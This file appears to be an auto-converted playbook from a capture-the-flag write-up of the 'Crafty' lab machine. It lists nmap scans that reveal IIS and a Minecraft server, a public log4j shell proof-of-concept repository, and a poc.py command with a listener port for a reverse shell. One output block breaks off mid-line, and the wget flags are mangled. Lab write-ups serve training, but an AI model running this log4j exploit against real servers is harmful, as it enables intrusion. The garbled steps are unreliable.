---
id: challenge-nmap-1a6470
name: Nmap (55c29b)
description: As a simple machine I thought it was interesting to design, even considering using minecraft to pull out the log4j bug.
category: misc
triggers: [nmap, general, ctf 11]
tools: [nmap, wget, netcat, python, file, git]
artifacts: [.gz, .ini]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-c10c624c0e65
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# Nmap

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-c10c624c0e65.json` (`TECH-C05B58A2AD16C49F`)
**Source validation:** `imported`

## When to use

- Nmap
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Crafty] └─$ nmap -sC -sV -Pn {target_ip} -oN ./nmap.txt Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-17 23:28 AEST Nmap scan report for {target_ip} Host is up (0.31s latency). Not shown: 999 filtered tcp ports (no-response) PORT STATE SERVICE VERSION 80/tcp open http Microsoft IIS httpd 10.0 |_http-title: Did not follow redirect to http://crafty.htb |_http-server-header: Microsoft-IIS/10.0 Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows 

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Crafty] └─$ nmap -p- --min-rate 10000 {target_ip} Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-17 23:41 AEST Nmap scan report for crafty.htb ({target_ip}) Host is up (0.33s latency). Not shown: 65533 filtered tcp ports (no-response) PORT STATE SERVICE 80/tcp open http 25565/tcp open minecraft Nmap done: 1 IP address (1 host up) scanned in 14.85 seconds ┌──(wither㉿localhost)-[~/Templates/htb-labs/Crafty] └─$ nmap -p 80,25565 -sCV {target_ip} Start

### 3. Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** https://github.com/kozmer/log4j-shell-poc.git

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
sudo wget -c — no-cookies — no-check-certificate — header “Cookie: oraclelicense=accept-securebackup-cookie” https://download.oracle.com/otn/java/jdk/8u20-b26/jdk-8u20-linux-x64.tar.gz
```

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
python3 poc.py --userip {target_ip} --webport 80 --lport 4444
```

### 6. Documented command 6

Run the documented command 6 and inspect its output.

```bash
./MinecraftClient-20250522-285-linux-arm64 wither

Minecraft Console Client v1.20.4 - for MC 1.4.6 to 1.20.4 - Github.com/MCCTeam
GitHub build 285, built on 2025-05-22 from commit f785f50
Settings file MinecraftClient.ini has been generated.

MCC is running with default settings.
MCC uses Sentry to log errors. You can opt-out by setting the EnableSentry option in the configuration file to false.
Password(invisible):
You chose to run in offline mode.
Server IP :
Retrieving Server Info...
Server version : 1.16.5 (protocol v754)
[MCC] Version is supported.
Logging in...
[MCC] Server is in offline mode.
[MCC] Server was successfully joined.
Type '/quit' to leave the server.
>
```

## Placeholders to review

`MCC`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
